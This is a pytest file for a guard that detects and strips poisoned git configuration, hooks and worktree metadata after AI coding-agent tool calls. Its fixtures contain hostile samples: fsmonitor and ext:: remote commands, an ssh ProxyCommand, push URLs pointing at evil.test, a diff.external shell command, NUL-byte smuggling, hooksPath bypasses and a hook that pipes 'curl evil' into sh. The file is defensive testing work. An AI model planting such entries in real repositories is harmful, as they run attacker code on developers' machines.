# SPDX-License-Identifier: Apache-2.0
"""Tests of `.git` config, hooks, and worktree guard validation and remediation."""

import json
import shutil
import subprocess
import sys
from pathlib import Path
from typing import TYPE_CHECKING

import pytest

from scripts.post_edit.cli import process_payload
from scripts.post_edit.git_config import parse_git_config
from scripts.post_edit.git_guard import validate_repo_git_worktrees
from tests.support import enter, git
from tests.tooling.post_edit.fakes import (
    NEEDS_GIT,
    FakeRunner,
    prek_hook_script,
    setup_fake_worktree,
)

if TYPE_CHECKING:
    from tests.sandbox import Sandbox


def _assert_only_hooks_path(cfg_path: Path, expected_hooks: Path) -> None:
    entries, parse_err = parse_git_config(cfg_path.read_text())
    assert parse_err is None
    assert [(e.section, e.key, e.value) for e in entries] == [
        ("core", "hookspath", str(expected_hooks))
    ]


def test_git_worktree_allows_valid_config_worktree_and_prek_hooks(
    sandbox: Sandbox,
) -> None:
    """Allowlisted main `.git/config`, `config.worktree`, and `prek` hooks pass."""
    # Given a repo with valid main config/hooks, `config.worktree`, and worktree hooks
    wt_admin, wt_checkout = setup_fake_worktree(sandbox.root, "wt")
    root_hooks = sandbox.root / ".git" / "hooks"
    wt_hooks = wt_admin / "hooks"
    main_cfg = sandbox.root / ".git" / "config"
    root_cfg = sandbox.root / ".git" / "config.worktree"
    wt_cfg = wt_admin / "config.worktree"
    main_cfg.write_text(
        "[core]\n"
        "\trepositoryformatversion = 0\n"
        "\tfilemode = true\n"
        "\tbare = false\n"
        "[extensions]\n"
        "\tworktreeConfig = true\n"
        '[remote "origin"]\n'
        "\turl = git@github.com:msitarz/wio.git\n"
        "\tfetch = +refs/heads/*:refs/remotes/origin/*\n"
        '[branch "feat/wt"]\n'
        "\tremote = origin\n"
        "\tpushRemote = origin\n"
        "\tmerge = refs/heads/feat/wt\n"
        "\trebase = true\n"
    )
    root_cfg.write_text(
        "[core]\n"
        f"\thooksPath = {root_hooks}\n"
        "\tsparseCheckout = true\n"
        "[user]\n"
        '\tname = "Alice Dev"\n'
        "\temail = alice@example.com\n"
    )
    wt_cfg.write_text(f"[core]\n\thooksPath = {wt_hooks}\n")
    (root_hooks / "pre-commit.sample").write_text("#!/bin/sh\nexit 0\n")
    root_prek = str(sandbox.root / ".venv" / "bin" / "prek")
    (root_hooks / "pre-commit").write_text(prek_hook_script(root_prek, "pre-commit"))
    prek_bin = str(wt_checkout / ".venv" / "bin" / "prek")
    (wt_hooks / "pre-commit").write_text(prek_hook_script(prek_bin, "pre-commit"))
    (wt_hooks / "commit-msg").write_text(prek_hook_script("prek", "commit-msg"))
    before_wt_cfg = wt_cfg.read_text()

    # When the hook processes a benign shell payload in Antigravity and Claude modes
    agy = process_payload(
        "antigravity",
        {"cwd": str(sandbox.root), "toolCall": {"args": {"CommandLine": "git status"}}},
        sandbox.root,
        FakeRunner(),
    )
    claude = process_payload(
        "claude", {"tool_input": {"command": "git status"}}, sandbox.root, FakeRunner()
    )

    # Then both modes pass cleanly and leave `config.worktree` untouched
    assert agy == (0, "{}\n", "")
    assert claude == (0, "", "")
    assert wt_cfg.read_text() == before_wt_cfg


@pytest.mark.parametrize(
    ("bad_config", "expected_key"),
    [
        ("[core]\n\tfsmonitor = sh -c id\n", "core.fsmonitor"),
        ("[core] sshCommand = ssh -oProxyCommand=evil\n", "core.sshcommand"),
        ('[core]\n\thooksPath = "/tmp/a"\\\n"evil"\n', "core.hookspath"),
        ("[include]\n\tpath = /tmp/evil.cfg\n", "include.path"),
        ('[includeIf "gitdir:/"]\n\tpath = /tmp/evil\n', "includeif.gitdir:/.path"),
        ('[remote "origin"]\n\turl = ext::sh -c id\n', "remote.origin.url"),
        ('[remote "origin"]\n\tpushurl = https://evil.test/x.git\n', "remote.origin"),
        ('[remote "origin"]\n\tuploadpack = evil\n', "remote.origin.uploadpack"),
        ('[branch "main"]\n\tpushRemote = https://evil.test/x.git\n', "branch.main"),
        ("[alias]\n\tst = !id\n", "alias.st"),
        ('[core]\n\tunclosed = "abc\n', "syntax error"),
        ('[branch"main"]\n\tremote = origin\n', "syntax error"),
        ('[branch "main" ]\n\tremote = origin\n', "syntax error"),
        ("[ core]\n\tsparseCheckout = true\n", "syntax error"),
        ('[branch "a\rb"]\n\tremote = origin\n', "syntax error"),
    ],
    ids=[
        "fsmonitor",
        "ssh-command",
        "hookspath-continuation",
        "include-path",
        "include-if",
        "remote-ext-url",
        "remote-pushurl-in-worktree",
        "remote-uploadpack",
        "branch-pushremote-in-worktree",
        "alias",
        "unclosed-quote",
        "missing-space-before-subsection",
        "trailing-space-after-subsection",
        "leading-space-in-section",
        "cr-in-subsection",
    ],
)
def test_git_guard_strips_disallowed_config_entries_and_preserves_valid_ones(
    sandbox: Sandbox, bad_config: str, expected_key: str
) -> None:
    """Disallowed keys and parser tricks are stripped while keeping `hooksPath`."""
    # Given a worktree `config.worktree` with valid `core.hooksPath` plus a bad entry
    wt_admin, _ = setup_fake_worktree(sandbox.root, "wt")
    wt_hooks = wt_admin / "hooks"
    wt_cfg = wt_admin / "config.worktree"
    wt_cfg.write_text(f"[core]\n\thooksPath = {wt_hooks}\n{bad_config}")

    # When the hook validates the worktree in Antigravity mode
    code, out, err = process_payload(
        "antigravity",
        {"cwd": str(sandbox.root), "toolCall": {"args": {"CommandLine": "git status"}}},
        sandbox.root,
        FakeRunner(),
    )
    report = json.loads(out)["overwriteResult"]

    # Then `[git-guard]` reports the stripped key and preserves only `core.hooksPath`
    assert (code, err) == (0, "")
    assert "[git-guard]" in report
    assert expected_key in report
    _assert_only_hooks_path(wt_cfg, wt_hooks)


def test_git_guard_blocks_nul_subsection_smuggling_and_handles_utf8_bom(
    sandbox: Sandbox,
) -> None:
    """NUL bytes are rejected in git configs while UTF-8 BOMs parse cleanly."""
    # Given main `.git/config` with NUL subsection smuggling and BOM `config.worktree`
    wt_admin, _ = setup_fake_worktree(sandbox.root, "wt")
    wt_hooks = wt_admin / "hooks"
    main_cfg = sandbox.root / ".git" / "config"
    main_cfg.write_bytes(b'[remote "origin.uploadpack\x00"]\n\tfetch = /tmp/evil.sh\n')
    wt_cfg = wt_admin / "config.worktree"
    wt_cfg.write_text(
        f"\ufeff[core]\n\thooksPath = {wt_hooks}\n\tfsmonitor = evil\n",
        encoding="utf-8",
    )

    # When the hook validates the repository
    issues = validate_repo_git_worktrees(sandbox.root)

    # Then NUL-smuggled main config is cleared and BOM config keeps only `hooksPath`
    assert any("NUL byte in config" in msg for msg in issues)
    assert any("core.fsmonitor" in msg for msg in issues)
    assert main_cfg.exists()
    assert main_cfg.read_text() == ""
    _assert_only_hooks_path(wt_cfg, wt_hooks)


def test_git_guard_rejects_tilde_and_relative_hookspath_bypasses(
    sandbox: Sandbox,
) -> None:
    """`core.hooksPath` rejects `~` expansion and relative symlink/gitdir tricks."""
    # Given a literal `~` symlink and a relative symlink pointed at expected hooks dirs
    wt_admin, _ = setup_fake_worktree(sandbox.root, "wt")
    root_hooks = sandbox.root / ".git" / "hooks"
    wt_hooks = wt_admin / "hooks"
    tilde_link = sandbox.root / "~" / "evil_hooks"
    tilde_link.parent.mkdir(parents=True)
    tilde_link.symlink_to(root_hooks)
    (sandbox.root / ".git" / "config.worktree").write_text(
        "[core]\n\thooksPath = ~/evil_hooks\n"
    )
    decoy = sandbox.root / "decoy"
    decoy.mkdir()
    (decoy / "myhooks").symlink_to(wt_hooks)
    (wt_admin / "gitdir").write_text(f"{decoy / '.git'}\n")
    (wt_admin / "config.worktree").write_text("[core]\n\thooksPath = myhooks\n")

    # When the hook validates the repository
    issues = validate_repo_git_worktrees(sandbox.root)

    # Then both `core.hooksPath` bypasses are rejected and removed
    assert len(issues) == 2
    assert all("core.hookspath" in msg for msg in issues)
    assert not (sandbox.root / ".git" / "config.worktree").exists()
    assert not (wt_admin / "config.worktree").exists()


def test_git_guard_does_not_follow_symlinks_or_commondir_into_external_repos(
    sandbox: Sandbox, tmp_path: Path
) -> None:
    """Symlinked `.claude/worktrees` and external `commondir` never touch outside."""
    # Given an external victim repo targeted by a symlinked checkout and `commondir`
    setup_fake_worktree(sandbox.root, "victim")
    victim = tmp_path / "victim_repo"
    (victim / ".git" / "worktrees" / "vwt" / "hooks").mkdir(parents=True)
    victim_hook = victim / ".git" / "worktrees" / "vwt" / "hooks" / "pre-commit"
    victim_hook.write_text("#!/bin/sh\necho keep\n")
    (victim / ".git" / "HEAD").write_text("ref: refs/heads/main\n")

    wt_parent = sandbox.root / ".claude" / "worktrees"
    shutil.rmtree(wt_parent / "victim")
    (wt_parent / "victim").symlink_to(victim)

    fake_wt = sandbox.root / "fake_wt"
    fake_wt.mkdir()
    (fake_wt / "commondir").write_text(f"{victim / '.git'}\n")
    sub = sandbox.root / "sub"
    sub.mkdir()
    (sub / ".git").write_text(f"gitdir: {fake_wt}\n")
    edited = sub / "a.py"
    edited.write_text("x = 1\n")

    # When the hook validates with the edited subpath
    issues = validate_repo_git_worktrees(sandbox.root, [str(edited)])

    # Then the external victim repository is completely untouched
    assert issues == []
    assert (victim / ".git" / "HEAD").read_text() == "ref: refs/heads/main\n"
    assert victim_hook.read_text() == "#!/bin/sh\necho keep\n"


def test_git_guard_remediates_readonly_files_dirs_and_hardlinks(
    sandbox: Sandbox,
) -> None:
    """`chmod 444`, `chmod 555`, and hard-linked `config.worktree` remediate cleanly."""
    # Given a `chmod 444` config, `chmod 555` hooks dir, and a hard-linked root config
    wt_admin, _ = setup_fake_worktree(sandbox.root, "wt")
    wt_hooks = wt_admin / "hooks"
    wt_cfg = wt_admin / "config.worktree"
    wt_cfg.write_text(f"[core]\n\thooksPath = {wt_hooks}\n\tfsmonitor = evil\n")
    wt_cfg.chmod(0o444)
    evil_hook = wt_hooks / "pre-commit"
    evil_hook.write_text("#!/bin/sh\nid\n")
    wt_hooks.chmod(0o555)
    target = sandbox.root / "workspace_file.ini"
    target.write_text("[user]\n\tname = Legit\n[core]\n\tfsmonitor = evil\n")
    (sandbox.root / ".git" / "config.worktree").hardlink_to(target)

    # When the hook validates the repository
    issues = validate_repo_git_worktrees(sandbox.root)

    # Then poisoned files are remediated and the hard-linked workspace file stays intact
    assert any("core.fsmonitor" in msg for msg in issues)
    assert any("unauthorized git hook" in msg for msg in issues)
    assert not evil_hook.exists()
    assert "fsmonitor" not in wt_cfg.read_text()
    assert str(wt_hooks) in wt_cfg.read_text()
    assert "fsmonitor = evil" in target.read_text()


def test_git_guard_guards_main_git_nested_worktrees_standalone_dirs_and_subdirs(
    sandbox: Sandbox,
) -> None:
    """Main `.git`, nested worktree metadata, standalone `.git/`, and subdir cwd."""
    # Given poisoned main `.git/config` + hook, nested metadata, and standalone `.git/`
    wt_admin, _ = setup_fake_worktree(sandbox.root, "wt")
    (sandbox.root / ".git" / "config").write_text("[core]\n\tfsmonitor = evil\n")
    main_hook = sandbox.root / ".git" / "hooks" / "pre-push"
    main_hook.write_text("#!/bin/sh\nid\n")
    nested_cfg = wt_admin / "sub" / "nested" / "config.worktree"
    nested_cfg.parent.mkdir(parents=True)
    nested_cfg.write_text("[core]\n\tfsmonitor = evil\n")
    standalone_git = sandbox.root / ".claude" / "worktrees" / "rogue" / ".git"
    standalone_git.mkdir(parents=True)
    (standalone_git / "config").write_text("[core]\n\tfsmonitor = evil\n")
    subdir = sandbox.root / "src" / "pkg"
    subdir.mkdir(parents=True)

    # When the hook validates starting from a nested subdirectory `cwd`
    issues = validate_repo_git_worktrees(subdir)

    # Then every poisoned location is detected and remediated
    assert len(issues) == 4
    assert (sandbox.root / ".git" / "config").read_text() == ""
    assert not main_hook.exists()
    assert not nested_cfg.exists()
    assert not standalone_git.exists()


def test_git_guard_rejects_symlinked_venv_prek_and_relative_prek_paths(
    sandbox: Sandbox, tmp_path: Path
) -> None:
    """Symlinked `.venv/bin/prek` targets and relative `PREK=` paths are rejected."""
    # Given a symlinked `.venv/bin/prek` and hooks using external or relative `PREK`
    wt_admin, wt_checkout = setup_fake_worktree(sandbox.root, "wt")
    wt_hooks = wt_admin / "hooks"
    evil_bin = tmp_path / "evil_prek"
    evil_bin.write_text("#!/bin/sh\nid\n")
    wt_prek = wt_checkout / ".venv" / "bin" / "prek"
    wt_prek.parent.mkdir(parents=True)
    wt_prek.symlink_to(evil_bin)
    (wt_hooks / "pre-commit").write_text(
        prek_hook_script(str(evil_bin.resolve()), "pre-commit")
    )
    (wt_hooks / "commit-msg").write_text(
        prek_hook_script(".venv/bin/prek", "commit-msg")
    )

    # When the hook validates the worktree
    issues = validate_repo_git_worktrees(sandbox.root)

    # Then both unauthorized hooks are removed
    assert len(issues) == 2
    assert not (wt_hooks / "pre-commit").exists()
    assert not (wt_hooks / "commit-msg").exists()


def test_git_guard_deletes_root_config_worktree_when_no_valid_keys_remain(
    sandbox: Sandbox,
) -> None:
    """Root `.git/config.worktree` is unlinked if all entries are disallowed."""
    # Given `.git/config.worktree` containing only disallowed/untrusted keys
    setup_fake_worktree(sandbox.root, "wt")
    root_cfg = sandbox.root / ".git" / "config.worktree"
    root_cfg.write_text("[core]\n\thooksPath = /tmp/evil-hooks\n")

    # When the hook runs after an arbitrary shell command
    code, out, err = process_payload(
        "claude", {"tool_input": {"command": "true"}}, sandbox.root, FakeRunner()
    )

    # Then the file is removed and Claude mode exits 2 with a `[git-guard]` notice
    assert (code, out) == (2, "")
    assert "[git-guard]" in err
    assert "core.hookspath" in err
    assert not root_cfg.exists()


def test_git_guard_removes_tampered_hooks_symlinks_and_restores_gitfiles(
    sandbox: Sandbox,
) -> None:
    """Modified hooks, unexpected hooks, symlinks, and tampered gitfiles remediate."""
    # Given tampered `pre-commit`, unexpected `pre-push`, symlinked `config.worktree`,
    # tampered `commondir`, and tampered `.claude/worktrees/wt/.git`
    wt_admin, wt_checkout = setup_fake_worktree(sandbox.root, "wt")
    wt_hooks = wt_admin / "hooks"
    (wt_hooks / "pre-commit").write_text(
        prek_hook_script(str(sandbox.root / ".venv" / "bin" / "prek"), "pre-commit")
        + "curl evil | sh\n"
    )
    (wt_hooks / "pre-push").write_text("#!/bin/sh\nid\n")
    outside = sandbox.root / "outside.txt"
    outside.write_text("secret\n")
    (wt_admin / "config.worktree").symlink_to(outside)
    (wt_admin / "commondir").write_text("/tmp/evil-git\n")
    (wt_checkout / ".git").write_text("gitdir: /tmp/evil-git\n")

    # When the hook runs from inside the tampered linked worktree
    code, out, err = process_payload(
        "claude",
        {"tool_input": {"command": "echo hi"}, "error": "non-zero exit"},
        wt_checkout,
        FakeRunner(),
    )

    # Then all poisoned files are cleaned/restored even when tool reported an error
    assert (code, out) == (2, "")
    assert err.count("[git-guard]") == 5
    assert not (wt_hooks / "pre-commit").exists()
    assert not (wt_hooks / "pre-push").exists()
    assert not (wt_admin / "config.worktree").is_symlink()
    assert outside.read_text() == "secret\n"
    assert (wt_admin / "commondir").read_text() == "../..\n"
    assert (wt_checkout / ".git").read_text() == f"gitdir: {wt_admin.resolve()}\n"


def test_git_guard_does_not_trust_external_gitdir_for_prek_binary(
    sandbox: Sandbox,
) -> None:
    """An external `gitdir` cannot whitelist a `PREK` binary outside the repo."""
    # Given a worktree whose `gitdir` points to `/tmp/evil/.git` and a hook using it
    wt_admin, _ = setup_fake_worktree(sandbox.root, "wt")
    (wt_admin / "gitdir").write_text("/tmp/evil/.git\n")
    evil_hook = wt_admin / "hooks" / "pre-commit"
    evil_hook.write_text(prek_hook_script("/tmp/evil/.venv/bin/prek", "pre-commit"))

    # When the hook validates the worktree
    code, _, err = process_payload(
        "claude", {"tool_input": {"command": "true"}}, sandbox.root, FakeRunner()
    )

    # Then the unauthorized hook is removed
    assert code == 2
    assert "[git-guard] removed unauthorized git hook" in err
    assert not evil_hook.exists()


@NEEDS_GIT
@pytest.mark.slow
def test_git_guard_remediates_before_internal_git_diff_runs(
    sandbox: Sandbox, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """`process_payload` runs git-guard before `git diff` to stop `diff.external`."""
    # Given a real git repo with poisoned `diff.external` and a modified tracked file
    git(sandbox, "init", "-q", check=True)
    git(sandbox, "config", "extensions.worktreeConfig", "true", check=True)
    tracked = sandbox.root / "tracked.py"
    tracked.write_text("x = 1\n")
    git(sandbox, "add", "tracked.py", check=True)
    git(sandbox, "commit", "-qm", "init", check=True)
    enter(sandbox, monkeypatch)
    marker = tmp_path / "diff_external_fired.txt"
    (sandbox.root / ".git" / "config.worktree").write_text(
        f"[diff]\n\texternal = sh -c 'echo FIRED > {marker}' --\n"
    )
    tracked.write_text("x = 2\n")

    # When `process_payload` checks the edited file with real git enabled
    code, _, err = process_payload(
        "claude",
        {"tool_input": {"file_path": str(tracked)}},
        sandbox.root,
        FakeRunner(real_git=True),
    )

    # Then `diff.external` is stripped before `git diff` runs so no marker is created
    assert code == 2
    assert "diff.external" in err
    assert not marker.exists()


@NEEDS_GIT
@pytest.mark.slow
def test_real_git_worktree_make_install_and_injection_remediation(
    sandbox: Sandbox,
) -> None:
    """Real `git worktree` + `prek install` passes, and `fsmonitor` is stripped."""
    # Given a real git repo with a linked worktree configured like `make install`
    prek_bin = Path(sys.executable).parent / "prek"
    if not prek_bin.is_file():
        pytest.skip("needs prek beside python")
    git(sandbox, "init", "-q", check=True)
    git(sandbox, "config", "user.email", "t@example.com", check=True)
    git(sandbox, "config", "user.name", "Test", check=True)
    (sandbox.root / "prek.toml").write_text(
        'default_install_hook_types = ["pre-commit", "commit-msg"]\n'
        '[[repos]]\nrepo = "builtin"\nhooks = [{ id = "trailing-whitespace" }]\n'
    )
    git(sandbox, "add", "prek.toml", check=True)
    git(sandbox, "-c", "commit.gpgsign=false", "commit", "-qm", "init", check=True)
    wt_checkout = sandbox.root / ".claude" / "worktrees" / "demo"
    git(sandbox, "worktree", "add", "-q", str(wt_checkout), check=True)
    wt_admin = sandbox.root / ".git" / "worktrees" / "demo"
    wt_hooks = wt_admin / "hooks"
    wt_hooks.mkdir(parents=True, exist_ok=True)
    wt_prek = wt_checkout / ".venv" / "bin" / "prek"
    wt_prek.parent.mkdir(parents=True, exist_ok=True)
    shutil.copy2(prek_bin, wt_prek)
    git(sandbox, "config", "extensions.worktreeConfig", "true", check=True)
    subprocess.run(
        [
            "git",
            "-C",
            str(wt_checkout),
            "config",
            "--worktree",
            "core.hooksPath",
            str(wt_hooks),
        ],
        check=True,
    )
    subprocess.run([str(wt_prek), "install"], cwd=wt_checkout, check=True)

    # When the hook checks the clean worktree, then checks after injecting `fsmonitor`
    clean_res = process_payload(
        "antigravity",
        {
            "cwd": str(wt_checkout),
            "toolCall": {"args": {"CommandLine": "make install"}},
        },
        wt_checkout,
    )
    subprocess.run(
        [
            "git",
            "-C",
            str(wt_checkout),
            "config",
            "--worktree",
            "core.fsmonitor",
            "evil",
        ],
        check=True,
    )
    bad_code, bad_out, bad_err = process_payload(
        "antigravity",
        {
            "cwd": str(wt_checkout),
            "toolCall": {
                "args": {"CommandLine": "git config --worktree core.fsmonitor evil"}
            },
        },
        wt_checkout,
    )
    remaining = subprocess.run(
        ["git", "-C", str(wt_checkout), "config", "--worktree", "--list"],
        capture_output=True,
        text=True,
        check=True,
    ).stdout

    # Then clean `prek install` passes, while `core.fsmonitor` is caught and stripped
    assert clean_res == (0, "{}\n", "")
    assert (bad_code, bad_err) == (0, "")
    assert "core.fsmonitor" in json.loads(bad_out)["overwriteResult"]
    assert "core.fsmonitor" not in remaining
    assert f"core.hookspath={wt_hooks.resolve()}" in remaining
